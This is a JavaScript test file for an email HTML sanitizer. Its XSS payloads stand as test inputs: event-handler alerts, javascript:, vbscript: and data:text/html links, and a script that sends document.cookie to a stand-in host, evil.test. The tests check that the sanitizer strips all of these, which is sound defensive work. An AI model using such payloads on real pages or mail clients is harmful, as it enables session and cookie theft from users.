import test from 'node:test';
import assert from 'node:assert/strict';
import { sanitizeEmailHtml } from '../src/lib/sanitizeHtml';

test('1. sanitizeEmailHtml remove scripts, iframes, svgs e event handlers inline', () => {
  const dirty = `
    <div>
      <p onclick="alert(1)">Olá</p>
      <script>fetch('https://evil.test?c=' + document.cookie)</script>
      <img src="https://www.wehosthere.com/logo.png" onerror="alert(2)" />
      <svg onload="alert(3)"><circle /></svg>
      <iframe src="https://evil.test"></iframe>
    </div>
  `;
  const clean = sanitizeEmailHtml(dirty);
  assert.equal(/<script/i.test(clean), false);
  assert.equal(/<iframe/i.test(clean), false);
  assert.equal(/<svg/i.test(clean), false);
  assert.equal(/\bonclick\s*=/i.test(clean), false);
  assert.equal(/\bonerror\s*=/i.test(clean), false);
  assert.equal(/\bonload\s*=/i.test(clean), false);
  assert.equal(clean.includes('Olá'), true);
  assert.equal(clean.includes('https://www.wehosthere.com/logo.png'), true);
});

test('2. sanitizeEmailHtml neutraliza esquemas javascript:, vbscript: e data:text/html', () => {
  const dirty = `
    <a href="javascript:alert(1)">Link 1</a>
    <a href="  JaVaScRiPt:alert(2)">Link 2</a>
    <a href="vbscript:msgbox(1)">Link 3</a>
    <img src="data:text/html,<script>alert(1)</script>" />
    <img src="data:image/png;base64,iVBORw0KGgo=" />
  `;
  const clean = sanitizeEmailHtml(dirty);
  assert.equal(/javascript:/i.test(clean), false);
  assert.equal(/vbscript:/i.test(clean), false);
  assert.equal(/data:text\/html/i.test(clean), false);
  assert.equal(clean.includes('data:image/png;base64,iVBORw0KGgo='), true);
});
